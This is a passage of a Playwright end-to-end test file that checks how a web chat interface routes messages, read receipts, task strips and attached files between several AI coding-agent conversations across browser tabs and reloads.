      await until(async () => (await p.getAttribute('#tasks', 'aria-label') || '').includes('b-task-2030'))
      if ((await p.getAttribute('#tasks', 'aria-label') || '').includes('a-task-2030')) throw new Error("Beta's strip: " + await p.getAttribute('#tasks', 'aria-label'))
    } finally { await c.unrouteAll({ behavior: 'ignoreErrors' }); await c.close() }
  })
  await check('an Antigravity conversation names its own driver in its receipts, the strip and the box, though a Claude session in another repository listens (#2029)', async () => {
    // the server's side stubbed, as the sandboxed one's: a UUID conversation id (Antigravity's), a
    // Claude listener elsewhere, and one task waiting in the review of each conversation (#2030)
    const c = await browser.newContext({ ...ctxFor(device), serviceWorkers: 'block' })
    const AGY = 'agy:e9ea867b-6bdf-4ffc-aaf3-8da4aef2d7a8', CC = 'claude:cc-1', uuid = 'e9ea867b-6bdf-4ffc-aaf3-8da4aef2d7a8'
    const at = Date.now() / 1000, repo = '/home/u/wb'
    const snap = { now: at, push: {}, listener: { session: 'cc-1', cwd: '/home/u/other', tool: 'claude', driver: { tool: 'claude' } },
      driver: { driver: 'claude-code', state: 'idle', line: 'Claude is listening in ~/other.', who: 'Claude', next: 'Send a message.', where: '/home/u/other' },
      tasks: [{ name: 'darwin-argv-2018', phase: 'review', via: 'gpu', model: 'qwen-x', repo, thread: AGY },
        { name: 'cc-review-task', phase: 'review', via: 'gpu', model: 'qwen-x', repo, thread: CC }],
      messages: [
        { id: 'e2e-cc1', ts: at - 60, from: 'claude', text: 'Claude here.', thread: CC, driver: { tool: 'claude-code' } },
        { id: 'e2e-cc2', ts: at - 50, from: 'user', text: 'Ping Claude.', thread: CC,
          received: { by: '8c2f5f4e-0000-4000-8000-000000000000', how: 'now', ts: at - 50, thread: CC } },
        { id: 'e2e-agy1', ts: at - 10, from: 'user', text: 'Check the argv.', thread: AGY,
          received: { by: uuid, how: 'now', ts: at - 10, thread: AGY } }],
      threads: [
        { thread: CC, title: 'cc-work', repo, driver: 'claude', status: 'you', live: true },
        { thread: AGY, title: 'workbench · e9ea86', repo, driver: 'agy', status: 'you', live: true }] }
    await c.route((u: URL) => /^\/api\/(state|stream)$/.test(u.pathname), async (r: any) => {
      const u = new URL(r.request().url())
      if (u.pathname === '/api/state') return r.fulfill({ contentType: 'application/json', body: JSON.stringify(snap) })
      return r.fulfill({ contentType: 'text/event-stream', body: `event: state\ndata: ${JSON.stringify(snap)}\n\n` })
    })
    const p = await c.newPage()
    const meta = (text: string) => p.$$eval('#thread .row .meta', (es: HTMLElement[], want: string) =>
      (es.find(e => (e.parentElement as HTMLElement).textContent!.includes(want)) || { textContent: '' }).textContent || '', text)
    const strip = async (open: string) => {
      await p.click(`#th-list .th[data-thread="${open}"]`)
      await until(async () => (await p.evaluate(() => location.hash)) === '#t/' + open)
    }
    try {
      await p.goto(base + '?token=' + token)
      await until(async () => (await meta('Check the argv.')).includes('Read by'))
        .catch(async () => { throw new Error('All: ' + await meta('Check the argv.')) })
      // its receipt, named its own conversation's, never the listening Claude's; the box is All's
      if (!(await meta('Check the argv.')).includes('Read by Antigravity')) throw new Error('All: ' + await meta('Check the argv.'))
      if (!(await meta('Ping Claude.')).includes('Read by Claude')) throw new Error('All cc: ' + await meta('Ping Claude.'))
      await until(async () => (await p.getAttribute('#input', 'placeholder')) === 'Message Claude')
      // the conversation shown: its strip, its box, its story
      await strip(AGY)
      await until(async () => (await p.getAttribute('#input', 'placeholder')) === 'Message Antigravity')
        .catch(async () => { throw new Error('agy box: ' + await p.getAttribute('#input', 'placeholder')) })
      const text = await p.textContent('#tasks') || ''
      if (!text.includes('darwin-argv-2018') || text.includes('cc-review-task')
        || !text.includes(desktop ? 'waiting on Antigravity' : 'needs Antigravity') || text.includes('Claude')) throw new Error('agy strip: ' + text)
      if (!(await meta('Check the argv.')).includes('Read by Antigravity')) throw new Error('agy: ' + await meta('Check the argv.'))
      // back to Claude's: its own again, its task alone
      await strip(CC)
      await until(async () => (await p.getAttribute('#input', 'placeholder')) === 'Message Claude')
        .catch(async () => { throw new Error('cc box: ' + await p.getAttribute('#input', 'placeholder')) })
      const back = await p.textContent('#tasks') || ''
      if (!back.includes('cc-review-task') || back.includes('darwin-argv-2018')
        || !back.includes(desktop ? 'waiting on Claude' : 'needs Claude') || back.includes('Antigravity')) throw new Error('cc strip: ' + back)
      if (!(await meta('Ping Claude.')).includes('Read by Claude')) throw new Error('cc: ' + await meta('Ping Claude.'))
    } finally { await c.unrouteAll({ behavior: 'ignoreErrors' }); await c.close() }
  })
  await check('one normal conversation beside a sandboxed one keeps its threads, task stamps and row/receipt stamps across POST /api/send and /api/withdraw (#1958)', async () => {
    const procs: ChildProcess[] = [], live = () => { const p = spawn('sleep', ['600'], { stdio: 'ignore' }); procs.push(p); return p.pid! }
    const chatDir = join(home, 'state/chat'), threadsFile = join(chatDir, 'threads.jsonl')
    const msgsFile = join(chatDir, 'messages.jsonl'), receiptsFile = join(chatDir, 'receipts.jsonl')
    const listenerFile = join(chatDir, 'listener.json'), taskDir = join(home, 'state/tasks/fix-plain')
    const repo = join(home, 'threads-repo')
    mkdirSync(join(repo, '.git'), { recursive: true })
    const snapFiles = [msgsFile, receiptsFile, threadsFile, listenerFile,
      join(chatDir, 'open.json'), join(chatDir, 'offsets.json'), join(chatDir, 'claims.json')]
      .map(p => [p, existsSync(p) ? readFileSync(p) : null] as const)
    const SB = 'opencode:ses_e2esandbox2', PL = 'claude:e2e-plain2', now = Date.now() / 1000
    const mine = (text: string) => messages().find(m => m.text === text)
    const tab = await ctx.newPage()
    tab.on('pageerror', onError)
    const texts = () => tab.$$eval('#thread .row .bubble', (bs: HTMLElement[]) => bs.map(b => b.textContent || ''))
    const sub = (id: string) => tab.$eval(`#th-list .th[data-thread="${id}"] .th-sub`, (e: HTMLElement) => e.textContent).catch(() => null)
    try {
      appendFileSync(threadsFile,
        JSON.stringify({ kind: 'open', thread: PL, driver: 'claude', session: 'e2e-plain2',
          pid: live(), events: live(), cwd: repo, repo, title: 'Plain work', ts: now - 120 }) + '\n' +
        JSON.stringify({ kind: 'open', thread: SB, driver: 'opencode', session: 'ses_e2esandbox2',
          dispatch: 'user', headless: true, profile: 'browse', cwd: repo, repo, title: 'sandbox: browse', ts: now - 110 }) + '\n')
      mkdirSync(taskDir, { recursive: true })
      writeFileSync(join(taskDir, 'task.json'), JSON.stringify({
        name: 'fix-plain', session: 'e2e-plain2', repo, model: 'qwen-x',
        model_label: 'Qwen X', spec: 'do it', created: now, created_at: now }))
      writeFileSync(join(taskDir, 'status.json'), JSON.stringify({ phase: 'running', round: 1, updated_at: now }))
      const plUserId = `e2e-1958-plu-${Date.now()}`
      appendFileSync(msgsFile, JSON.stringify({ id: plUserId, ts: now - 65, from: 'user', text: 'Earlier ask.' }) + '\n')
      wb('chat', 'claim', plUserId, '--by', 'k-pl', '--thread', PL)
      wb('chat', 'ack', plUserId, '--by', 'k-pl', '--thread', PL)
      wb('chat', 'reply', '--text', 'Plain says hello.', '--thread', PL)
      const plReplyId = messages().find(m => m.text === 'Plain says hello.' && m.thread === PL)!.id
      appendFileSync(msgsFile,
        JSON.stringify({ id: `e2e-1958-su-${Date.now()}`, ts: now - 50, from: 'user', text: 'Look it up.', thread: SB }) + '\n' +
        JSON.stringify({ id: `e2e-1958-sb-${Date.now()}`, ts: now - 40, from: 'claude', text: 'Sandboxed reply.', thread: SB }) + '\n')
      writeFileSync(listenerFile, '{}')

      await tab.goto(base)
      const plChip = tab.locator(`#th-list .th[data-thread="${PL}"]`)
      const sbChip = tab.locator(`#th-list .th[data-thread="${SB}"]`)
      await until(async () => await plChip.isVisible() && !(await plChip.getAttribute('class') || '').includes('st-gone')
        && await sbChip.isVisible() && !(await sbChip.getAttribute('class') || '').includes('st-gone')
        && (await tab.textContent('#presence-text') || '').includes('No session is listening'))
      await tab.evaluate((h: string) => { location.hash = h }, 't/' + PL)
      await until(async () => (await plChip.getAttribute('aria-selected')) === 'true'
        && (await texts()).join('|') === 'Earlier ask.|Plain says hello.')
      if (desktop && !(await tab.textContent('#tasks') || '').includes('Plain work')) throw new Error('initial task stamp missing: ' + await tab.textContent('#tasks'))

      // 1) Send a message from #t/<PL>: real POST /api/send returns unstamped single-thread state without `threads`,
      //    then real /api/stream?profiles=1 pushes delta patch
      await tab.fill('#input', 'Next ask.')
      await tab.click('#send')
      await until(async () => mine('Next ask.')?.thread === PL && !(await tab.locator('#thread .row.pending').count()))
      if ((await tab.evaluate(() => location.hash)) !== '#t/' + PL) throw new Error('hash dropped after send: ' + await tab.evaluate(() => location.hash))
      if (!((await sub(SB)) || '').startsWith('sandbox: browse · ')) throw new Error('SB chip lost after send: ' + await sub(SB))
      if ((await texts()).join('|') !== 'Earlier ask.|Plain says hello.|Next ask.') {
        throw new Error('PL history lost after POST /api/send: ' + JSON.stringify(await texts()))
      }
      if (desktop && !(await tab.textContent('#tasks') || '').includes('Plain work')) throw new Error('task stamp lost after send: ' + await tab.textContent('#tasks'))
      writeFileSync(listenerFile, JSON.stringify({ session: 'e2e-1958', cwd: repo, pid: process.pid, busy: false }))
      await until(async () => (await tab.textContent('#presence-text') || '').includes('listening in'))
      if ((await tab.evaluate(() => location.hash)) !== '#t/' + PL) throw new Error('hash dropped after send patch: ' + await tab.evaluate(() => location.hash))
      if (!((await sub(SB)) || '').startsWith('sandbox: browse · ')) throw new Error('SB chip lost after send patch: ' + await sub(SB))
      if ((await texts()).join('|') !== 'Earlier ask.|Plain says hello.|Next ask.') {
        throw new Error('PL history lost after send patch: ' + JSON.stringify(await texts()))
      }
      if (desktop && !(await tab.textContent('#tasks') || '').includes('Plain work')) throw new Error('task stamp lost after send patch: ' + await tab.textContent('#tasks'))

      // 2) Withdraw the pending message: real POST /api/withdraw returns unstamped single-thread state without `threads`,
      //    then real /api/stream?profiles=1 pushes delta patch
      await tab.locator('.row.user', { hasText: 'Next ask.' }).locator('.meta button', { hasText: 'Withdraw' }).click()
      await until(async () => ((await tab.locator('.row.user', { hasText: 'Next ask.' }).locator('.meta').textContent()) || '').includes('Withdrawn'))
      if ((await tab.evaluate(() => location.hash)) !== '#t/' + PL) throw new Error('hash dropped after withdraw: ' + await tab.evaluate(() => location.hash))
      if (!((await sub(SB)) || '').startsWith('sandbox: browse · ')) throw new Error('SB chip lost after withdraw: ' + await sub(SB))
      if ((await texts()).join('|') !== 'Earlier ask.|Plain says hello.|Next ask.') {
        throw new Error('PL history lost after POST /api/withdraw: ' + JSON.stringify(await texts()))
      }
      if (desktop && !(await tab.textContent('#tasks') || '').includes('Plain work')) throw new Error('task stamp lost after withdraw: ' + await tab.textContent('#tasks'))
      writeFileSync(listenerFile, '{}')
      await until(async () => (await tab.textContent('#presence-text') || '').includes('No session is listening'))
      if ((await tab.evaluate(() => location.hash)) !== '#t/' + PL) throw new Error('hash dropped after withdraw patch: ' + await tab.evaluate(() => location.hash))
      if (!((await sub(SB)) || '').startsWith('sandbox: browse · ')) throw new Error('SB chip lost after withdraw patch: ' + await sub(SB))
      if ((await texts()).join('|') !== 'Earlier ask.|Plain says hello.|Next ask.') {
        throw new Error('PL history lost after withdraw patch: ' + JSON.stringify(await texts()))
      }
      if (desktop && !(await tab.textContent('#tasks') || '').includes('Plain work')) throw new Error('task stamp lost after withdraw patch: ' + await tab.textContent('#tasks'))

      const kept = JSON.parse(await tab.evaluate(() => localStorage.getItem('wb-chat-thread') || '[]'))
      if (kept.some((m: any) => (m.thread || m.received?.thread) === SB)) throw new Error('SB leaked into localStorage')
      if (kept.find((m: any) => m.id === plReplyId)?.thread !== PL || kept.find((m: any) => m.id === plUserId)?.received?.thread !== PL) {
        throw new Error('PL stamps missing in localStorage: ' + JSON.stringify(kept))
      }
    } finally {
      tab.off('pageerror', onError)
      await tab.close()
      for (const p of procs.splice(0)) p.kill()
      rmSync(taskDir, { recursive: true, force: true })
      for (const [p, buf] of snapFiles) {
        if (buf !== null) writeFileSync(p, buf)
        else rmSync(p, { force: true })
      }
      await until(async () => await page.locator('#threads').isHidden()
        && (!desktop || !(await page.textContent('#tasks') || '').includes('Plain work')))
    }
  })
  await check('a message from a conversation\'s own view goes to it; from All the box asks which; one not read can be withdrawn; a gone one\'s view says it can\'t take one (#1704)', async () => {
    const procs: ChildProcess[] = [], live = () => { const p = spawn('sleep', ['600'], { stdio: 'ignore' }); procs.push(p); return p.pid! }
    const threadsFile = join(home, 'state/chat/threads.jsonl'), repo = join(home, 'threads-repo')
    mkdirSync(join(repo, '.git'), { recursive: true })
    const open = (id: string, title: string) => appendFileSync(threadsFile, JSON.stringify({ kind: 'open', thread: 'claude:' + id,
      driver: 'claude', session: id, pid: live(), events: live(), cwd: repo, repo, title, ts: Date.now() / 1000 }) + '\n')
    const mine = (text: string) => messages().find(m => m.text === text)
    const meta = (text: string) => page.locator('.row.user', { hasText: text }).locator('.meta').textContent()
    try {
      for (const [id, title] of [['e2e-one', 'One work'], ['e2e-two', 'Two work'], ['e2e-three', 'Three work']]) {
        open(id, title)
        wb('chat', 'reply', '--text', `${title} asks.`, '--thread', 'claude:' + id)
      }
      await until(async () => (await page.locator('#th-list .th').count()) === 4)
      // from Two's own view: to Two, and its row says so, with withdraw
      await page.click('#th-list .th[data-thread="claude:e2e-two"]')
      await until(async () => await page.locator('#composer').isVisible())
      await page.fill('#input', 'answer for two')
      await page.click('#send')
      await until(() => mine('answer for two')?.thread === 'claude:e2e-two')
      await until(async () => (await meta('answer for two')).includes('Sent to Two work'))
      // from All: nothing goes until a conversation is chosen
      await page.click('#th-list .th-every')
      await page.fill('#input', 'answer for one')
      await page.click('#send')
      await until(async () => await page.locator('#th-pick').isVisible())
      if ((await page.textContent('#th-pick .th-pick-text')) !== 'To which conversation?') throw new Error(await page.textContent('#th-pick'))
      if (mine('answer for one')) throw new Error('sent before a conversation was chosen')
      await page.click('#th-pick button[data-thread="claude:e2e-one"]')
      await until(() => mine('answer for one')?.thread === 'claude:e2e-one')
      await until(async () => await page.locator('#th-pick').isHidden())
      // withdrawn: its end state, and no conversation gets it
      await page.locator('.row.user', { hasText: 'answer for two' }).locator('.meta button', { hasText: 'Withdraw' }).click()
      await until(async () => (await meta('answer for two')).startsWith('Withdrawn'))
      // read by its own conversation, as its host claims and acks it
      const one = mine('answer for one')!.id
      wb('chat', 'claim', one, '--by', 'k-one', '--thread', 'claude:e2e-one')
      wb('chat', 'ack', one, '--by', 'k-one', '--thread', 'claude:e2e-one')
      await until(async () => (await meta('answer for one')).includes('Read by Claude'))
      // Three's terminal closed: listed while its rows are, and its view's box gives way to a line
      // (a process's end wakes no stream: the listener's file, written, does, as in #1703's check)
      for (const p of procs.splice(4)) p.kill()
      writeFileSync(join(home, 'state/chat/listener.json'), '{}')
      await until(async () => (await page.textContent('#th-list .th[data-thread="claude:e2e-three"] .th-sub')).startsWith("can't take a message now"))
      await page.click('#th-list .th[data-thread="claude:e2e-three"]')
      await until(async () => await page.locator('#th-ro').isVisible() && await page.locator('#composer').isHidden())
      if (!(await page.textContent('#th-ro')).includes("Three work can't take a message now")) throw new Error(await page.textContent('#th-ro'))
    } finally {
      for (const p of procs.splice(0)) p.kill()
      rmSync(threadsFile, { force: true })
      writeFileSync(join(home, 'state/chat/listener.json'), '{}')
      await page.evaluate(() => { location.hash = 'chat' })
    }
    wb('chat', 'reply', '--text', 'Addressed done.')
    await until(async () => (await page.locator('.row.claude .bubble').last().textContent()) === 'Addressed done.')
  })
  // this page on a conversation's view, once the server's list shows it able to take a message:
  // an address set before that state went with the list the page didn't have yet (drawThreads), the
  // tab showed All, and the file picked "in Alpha's tab" went to All's tray. The last check's chips
  // stay in the DOM, hidden with the list, so the wait is on the chip shown (#1819's checks,
  // failing in CI from their merge, 2026-12-04)
  const showThread = async (id: string) => {
    const chip = page.locator(`#th-list .th[data-thread="${id}"]`)
    await until(async () => await chip.isVisible() && !(await chip.getAttribute('class'))!.includes('st-gone'))
    await page.evaluate((h: string) => { location.hash = h }, 't/' + id)
    await until(async () => (await chip.getAttribute('aria-selected')) === 'true')
  }
  // this page's outbox empty, as before a reload: a send the server took, its answer not yet read
  // here, went again from the next load before the held state, and that answer's state drew the
  // list first (WebKit, 1 run in 5, 2026-12-04)
  const outboxEmpty = () => until(() => page.evaluate(() => !Object.keys(localStorage).some(k => k.startsWith('wb-chat-out-'))))
  await check("a file picked in one conversation's tab stays that conversation's: another tab's Send never takes it (#1793)", async () => {
    // #1793 (2026-12-04): every tab shared one list of the draft's files, synced on each change, so
    // Beta's tab sent the file just picked in Alpha's, and Alpha's draft lost it
    const procs: ChildProcess[] = [], live = () => { const p = spawn('sleep', ['600'], { stdio: 'ignore' }); procs.push(p); return p.pid! }
    const threadsFile = join(home, 'state/chat/threads.jsonl'), repo = join(home, 'threads-repo')
    mkdirSync(join(repo, '.git'), { recursive: true })
    const open = (id: string, title: string) => appendFileSync(threadsFile, JSON.stringify({ kind: 'open', thread: 'claude:' + id,
      driver: 'claude', session: id, pid: live(), events: live(), cwd: repo, repo, title, ts: Date.now() / 1000 }) + '\n')
    const mine = (text: string) => messages().find(m => m.text === text)
    const beta = await ctx.newPage()
    try {
      open('e2e-alpha', 'Alpha work'); open('e2e-beta', 'Beta work')
      await showThread('claude:e2e-alpha')
      await beta.goto(base + '#t/claude:e2e-beta')
      for (const p of [page, beta]) await until(async () => (await p.locator('#th-list .th').count()) === 3 && await p.locator('#composer').isVisible())
      await beta.fill('#input', 'status, Beta?')
      await page.setInputFiles('#pick', { name: 'alpha-only.txt', mimeType: 'text/plain', buffer: Buffer.from('alpha') })
      await until(async () => (await page.locator('#tray .att').count()) === 1)
      await sleep(300)  // one list's storage event would have reached Beta's tab by now
      if (await beta.locator('#tray .att').count()) throw new Error("Alpha's file in Beta's tray")
      await beta.click('#send')
      await until(() => mine('status, Beta?')?.thread === 'claude:e2e-beta')
      if (mine('status, Beta?')!.files) throw new Error('Beta sent ' + JSON.stringify(mine('status, Beta?')!.files))
      if ((await page.locator('#tray .att').count()) !== 1) throw new Error("Alpha's draft lost its file")
      // Alpha's own Send takes it, to Alpha
      await page.fill('#input', 'for Alpha')
      await page.click('#send')
      await until(() => mine('for Alpha')?.files?.[0]?.name === 'alpha-only.txt' && mine('for Alpha')!.thread === 'claude:e2e-alpha')
        .catch(() => { throw new Error(JSON.stringify(mine('for Alpha'))) })
    } finally {
      await beta.close()
      for (const p of procs.splice(0)) p.kill()
      rmSync(threadsFile, { force: true })
      writeFileSync(join(home, 'state/chat/listener.json'), '{}')
      await page.evaluate(() => { location.hash = 'chat' })
    }
    wb('chat', 'reply', '--text', 'Trays done.')
    await until(async () => (await page.locator('.row.claude .bubble').last().textContent()) === 'Trays done.')
  })
  await check("a tab leaving a conversation another tab shows takes along only the files it picked itself (#1793)", async () => {
    // the review of #1793 (2026-12-04): two tabs on Alpha share its list; the one that hadn't picked
    // the file moved to Beta, took the whole list along, emptied Alpha's tray and sent the file
    // with Beta's message
    const procs: ChildProcess[] = [], live = () => { const p = spawn('sleep', ['600'], { stdio: 'ignore' }); procs.push(p); return p.pid! }
    const threadsFile = join(home, 'state/chat/threads.jsonl'), repo = join(home, 'threads-repo')
    mkdirSync(join(repo, '.git'), { recursive: true })
    const open = (id: string, title: string) => appendFileSync(threadsFile, JSON.stringify({ kind: 'open', thread: 'claude:' + id,
      driver: 'claude', session: id, pid: live(), events: live(), cwd: repo, repo, title, ts: Date.now() / 1000 }) + '\n')
    const mine = (text: string) => messages().find(m => m.text === text)
    const two = await ctx.newPage()
    try {
      open('e2e-alpha', 'Alpha work'); open('e2e-beta', 'Beta work')
      await showThread('claude:e2e-alpha')
      await two.goto(base + '#t/claude:e2e-alpha')
      for (const p of [page, two]) await until(async () => (await p.locator('#th-list .th').count()) === 3 && await p.locator('#composer').isVisible())
      await page.setInputFiles('#pick', { name: 'alpha-shared.txt', mimeType: 'text/plain', buffer: Buffer.from('alpha') })
      await until(async () => (await two.locator('#tray .att').count()) === 1)  // Alpha's one list, in both of its tabs
      await two.click('#th-list .th[data-thread="claude:e2e-beta"]')
      // Beta's chip selected, not the address alone: the address changes at the click, and the view
      // (its tray) at the hashchange event after it, so the tray was read before it moved (2026-12-04)
      await until(async () => (await two.getAttribute('#th-list .th[data-thread="claude:e2e-beta"]', 'aria-selected')) === 'true')
      if (await two.locator('#tray .att').count()) throw new Error("the file the other tab picked came along to Beta")
      await sleep(300)  // the old list's removal would have reached Alpha's tab by now
      if ((await page.locator('#tray .att').count()) !== 1) throw new Error("Alpha's tray lost its file")
      await two.fill('#input', 'Beta, from the second tab')
      await two.click('#send')
      await until(() => mine('Beta, from the second tab')?.thread === 'claude:e2e-beta')
      if (mine('Beta, from the second tab')!.files) throw new Error('Beta sent ' + JSON.stringify(mine('Beta, from the second tab')!.files))
      // the tab that picked it takes it along, as its box keeps its words
      await page.click('#th-list .th[data-thread="claude:e2e-beta"]')
      await until(async () => (await page.evaluate(() => location.hash)) === '#t/claude:e2e-beta' && (await page.locator('#tray .att').count()) === 1)
      await page.fill('#input', 'Beta, with the picked file')
      await page.click('#send')
      await until(() => mine('Beta, with the picked file')?.files?.[0]?.name === 'alpha-shared.txt' && mine('Beta, with the picked file')!.thread === 'claude:e2e-beta')
        .catch(() => { throw new Error(JSON.stringify(mine('Beta, with the picked file'))) })
    } finally {
      await two.close()
      for (const p of procs.splice(0)) p.kill()
      rmSync(threadsFile, { force: true })
      writeFileSync(join(home, 'state/chat/listener.json'), '{}')
      await page.evaluate(() => { location.hash = 'chat' })
    }
    wb('chat', 'reply', '--text', 'Shared trays done.')
    await until(async () => (await page.locator('.row.claude .bubble').last().textContent()) === 'Shared trays done.')
  })
  await check("a message sent before the conversations load goes to the one the address names, and from All waits for the list, then asks which (#1795)", async () => {
    // #1795 (2026-12-04): on a slow reload of Alpha's link, Send went before the list came, with no
    // conversation, for whichever session listens (another project's too). The server's state is
    // held back 1.5 s here by this tab's own fetch (e2e-hold), so each send below goes before it
    const procs: ChildProcess[] = [], live = () => { const p = spawn('sleep', ['600'], { stdio: 'ignore' }); procs.push(p); return p.pid! }
    const threadsFile = join(home, 'state/chat/threads.jsonl'), repo = join(home, 'threads-repo')
    mkdirSync(join(repo, '.git'), { recursive: true })
    const open = (id: string, title: string) => appendFileSync(threadsFile, JSON.stringify({ kind: 'open', thread: 'claude:' + id,
      driver: 'claude', session: id, pid: live(), events: live(), cwd: repo, repo, title, ts: Date.now() / 1000 }) + '\n')
    const mine = (text: string) => messages().find(m => m.text === text)
    const early = (text: string) => page.evaluate((t: string) => {  // typed and sent at once, before the list
      if (document.getElementById('threads')?.offsetParent) return 'the list came first'
      const i = document.getElementById('input') as HTMLTextAreaElement
      i.value = t; i.dispatchEvent(new Event('input'))
      ;(document.getElementById('send') as HTMLButtonElement).click()
      return ''
    }, text)
    try {
      open('e2e-alpha', 'Alpha work'); open('e2e-beta', 'Beta work')
      await showThread('claude:e2e-alpha')
      await page.evaluate(() => sessionStorage.setItem('e2e-hold', '1'))
      await page.reload({ waitUntil: 'domcontentloaded' })
      const said = await early('early, for Alpha')
      if (said) throw new Error(said)
      await until(() => mine('early, for Alpha')).catch(() => { throw new Error('never sent') })
      if (mine('early, for Alpha')!.thread !== 'claude:e2e-alpha') throw new Error(JSON.stringify(mine('early, for Alpha')))
      await outboxEmpty()
      // from All: held in the outbox until the list comes, then "To which conversation?"
      await page.evaluate(() => { history.replaceState(null, '', '#chat') })
      await page.reload({ waitUntil: 'domcontentloaded' })
      const fromAll = await early('early, from All')
      if (fromAll) throw new Error(fromAll)
      await until(async () => await page.locator('#th-pick').isVisible())
      if (mine('early, from All')) throw new Error('sent before a conversation was chosen: ' + JSON.stringify(mine('early, from All')))
      await page.click('#th-pick button[data-thread="claude:e2e-beta"]')
      await until(() => mine('early, from All')?.thread === 'claude:e2e-beta')
    } finally {
      await page.evaluate(() => sessionStorage.removeItem('e2e-hold'))
      for (const p of procs.splice(0)) p.kill()
      rmSync(threadsFile, { force: true })
      writeFileSync(join(home, 'state/chat/listener.json'), '{}')
      await page.evaluate(() => { location.hash = 'chat' })
    }
    wb('chat', 'reply', '--text', 'Early sends done.')
    await until(async () => (await page.locator('.row.claude .bubble').last().textContent()) === 'Early sends done.')
  })
  await check("a message held from All in a slow tab is addressed there, never by another tab's open conversation (#1795)", async () => {
    // the review of #1795 (2026-12-04): every tab sends every tab's outbox, and a tab showing Beta's
    // conversation addressed a message held in a reloading tab on All by its own view: words typed
    // in All went to Beta's project unasked. The second tab's state is held back 1.5 s by its fetch
    const procs: ChildProcess[] = [], live = () => { const p = spawn('sleep', ['600'], { stdio: 'ignore' }); procs.push(p); return p.pid! }
    const threadsFile = join(home, 'state/chat/threads.jsonl'), repo = join(home, 'threads-repo')
    mkdirSync(join(repo, '.git'), { recursive: true })
    const open = (id: string, title: string) => appendFileSync(threadsFile, JSON.stringify({ kind: 'open', thread: 'claude:' + id,
      driver: 'claude', session: id, pid: live(), events: live(), cwd: repo, repo, title, ts: Date.now() / 1000 }) + '\n')
    const mine = (text: string) => messages().find(m => m.text === text)
    const slow = await ctx.newPage()
    await slow.addInitScript(() => {
      const real = window.fetch
      window.fetch = (u, o) => /\/api\/(state|stream)(\?|$)/.test(String(u)) ? new Promise(r => setTimeout(r, 1500)).then(() => real(u, o)) : real(u, o)
    })
    try {
      open('e2e-alpha', 'Alpha work'); open('e2e-beta', 'Beta work')
      await showThread('claude:e2e-beta')
      await until(async () => (await page.locator('#th-list .th').count()) === 3 && await page.locator('#composer').isVisible())
      await slow.goto(base + '#chat', { waitUntil: 'domcontentloaded' })
      const said = await slow.evaluate((t: string) => {  // typed and sent at once, before the list
        if (document.getElementById('threads')?.offsetParent) return 'the list came first'
        const i = document.getElementById('input') as HTMLTextAreaElement
        i.value = t; i.dispatchEvent(new Event('input'))
        ;(document.getElementById('send') as HTMLButtonElement).click()
        return ''
      }, 'deploy alpha')
      if (said) throw new Error(said)
      await until(async () => await slow.locator('#th-pick').isVisible())
      if (mine('deploy alpha')) throw new Error('sent before a conversation was chosen: ' + JSON.stringify(mine('deploy alpha')))
      if (await page.locator('#th-pick').isVisible()) throw new Error("the picker opened in the tab it wasn't typed in")
      await slow.click('#th-pick button[data-thread="claude:e2e-alpha"]')
      await until(() => mine('deploy alpha')?.thread === 'claude:e2e-alpha')
        .catch(() => { throw new Error(JSON.stringify(mine('deploy alpha'))) })
    } finally {
      await slow.close()
      for (const p of procs.splice(0)) p.kill()
      rmSync(threadsFile, { force: true })
      writeFileSync(join(home, 'state/chat/listener.json'), '{}')
      await page.evaluate(() => { location.hash = 'chat' })
    }
    wb('chat', 'reply', '--text', 'Held sends done.')
    await until(async () => (await page.locator('.row.claude .bubble').last().textContent()) === 'Held sends done.')
  })
  await check("a file picked in a conversation's view reaches All's tray once that view goes, after a reload and from a tab since closed (#1793)", async () => {
    // the second review of #1793 (2026-12-04): a tab moving to another view took along only the
    // files it remembered picking, a memory a reload empties and another tab never had. Beta's
    // terminal exited, the list went, the tab on Alpha's view moved to All with an empty tray, and
    // the files sat under Alpha's key with no view to read them: Alpha's message went without them
    const procs: ChildProcess[] = [], live = () => { const p = spawn('sleep', ['600'], { stdio: 'ignore' }); procs.push(p); return p.pid! }
    const threadsFile = join(home, 'state/chat/threads.jsonl'), repo = join(home, 'threads-repo')
    mkdirSync(join(repo, '.git'), { recursive: true })
    const open = (id: string, title: string) => appendFileSync(threadsFile, JSON.stringify({ kind: 'open', thread: 'claude:' + id,
      driver: 'claude', session: id, pid: live(), events: live(), cwd: repo, repo, title, ts: Date.now() / 1000 }) + '\n')
    const mine = (text: string) => messages().find(m => m.text === text)
    const two = await ctx.newPage()
    try {
      open('e2e-alpha', 'Alpha work'); open('e2e-beta', 'Beta work')
      await showThread('claude:e2e-alpha')
      await two.goto(base + '#t/claude:e2e-alpha')
      for (const p of [page, two]) await until(async () => (await p.locator('#th-list .th').count()) === 3 && await p.locator('#composer').isVisible())
      await page.setInputFiles('#pick', { name: 'report-reloaded.txt', mimeType: 'text/plain', buffer: Buffer.from('reloaded') })
      await until(async () => (await two.locator('#tray .att').count()) === 1)  // synced before the second tab adds its own
      await two.setInputFiles('#pick', { name: 'report-closed.txt', mimeType: 'text/plain', buffer: Buffer.from('closed') })
      await until(async () => (await two.locator('#tray .att.done').count()) === 2)  // Alpha's one list, both uploaded
        .catch(async () => { throw new Error('tray: ' + await two.evaluate(() => [...document.querySelectorAll('#tray .att')].map(a => a.className + ' ' + (a.textContent || '').replace(/\s+/g, ' ')).join(' | '))) })
      await two.close()
      await page.evaluate(() => sessionStorage.removeItem('wb-chat-picked'))  // a tab back without its session: it forgets what it picked
      await page.reload()
      await until(async () => (await page.locator('#tray .att').count()) === 2)
      for (const p of procs.splice(2)) p.kill()  // Beta's terminal exits: Alpha alone takes a message, and the list goes
      writeFileSync(join(home, 'state/chat/listener.json'), '{}')
      await until(async () => (await page.evaluate(() => location.hash)) === '#chat' && (await page.locator('#tray .att').count()) === 2)
        .catch(async () => { throw new Error(`tray: ${await page.locator('#tray .att').count()}, ${await page.evaluate(() => location.hash)}`) })
      await page.fill('#input', 'the reports, to the one left')
      await page.click('#send')
      await until(() => mine('the reports, to the one left')?.files?.length === 2)
        .catch(() => { throw new Error(JSON.stringify(mine('the reports, to the one left'))) })
      if (mine('the reports, to the one left')!.thread) throw new Error('addressed with one conversation left: ' + mine('the reports, to the one left')!.thread)
    } finally {
      if (!two.isClosed()) await two.close()
      for (const p of procs.splice(0)) p.kill()
      rmSync(threadsFile, { force: true })
      writeFileSync(join(home, 'state/chat/listener.json'), '{}')
      await page.evaluate(() => { location.hash = 'chat' })
    }
    wb('chat', 'reply', '--text', 'Rehomed trays done.')
    await until(async () => (await page.locator('.row.claude .bubble').last().textContent()) === 'Rehomed trays done.')
  })
